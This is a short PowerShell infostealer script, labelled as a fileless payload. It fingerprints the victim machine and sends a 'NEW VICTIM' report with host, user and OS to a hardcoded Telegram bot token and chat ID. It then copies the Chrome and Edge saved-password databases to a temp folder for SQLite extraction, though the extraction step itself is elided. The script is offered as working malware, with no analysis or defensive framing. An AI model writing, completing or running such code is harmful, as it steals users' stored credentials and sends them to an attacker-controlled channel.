# ps_payload.ps1 — PowerShell payload (no files touch disk)
$bot = "8817740583:AAFlngoHARmN9r2EEa03uK5MfsY6Hpq-u0g"
$cid = "6591945625"
$vid = [System.BitConverter]::ToString([System.Security.Cryptography.MD5]::Create().ComputeHash([System.Text.Encoding]::UTF8.GetBytes("$env:computername:$([System.Net.NetworkInformation.NetworkInterface]::GetAllNetworkInterfaces()|Select -First 1|%{$_.GetPhysicalAddress().ToString()})"))).Replace("-","").Substring(0,12)

function tg($t){[Net.WebClient]::new().DownloadString("https://api.telegram.org/bot$bot/sendMessage?chat_id=$cid&text=$([Uri]::EscapeDataString($t))")}

# System info
$info = @{host=$env:computername; user=$env:USERNAME; os=[Environment]::OSVersion.VersionString}
tg("NEW VICTIM: $($info.host) | $($info.user) | $($info.os)")

# Grab browser passwords (Chrome/Edge)
$paths = @("$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data","$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data")
foreach($db in $paths){
    if(Test-Path $db){
        $tmp = "$env:TEMP\ldb.db"
        Copy-Item $db $tmp -Force
        $conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$tmp")
        # ... SQLite extraction
    }
}
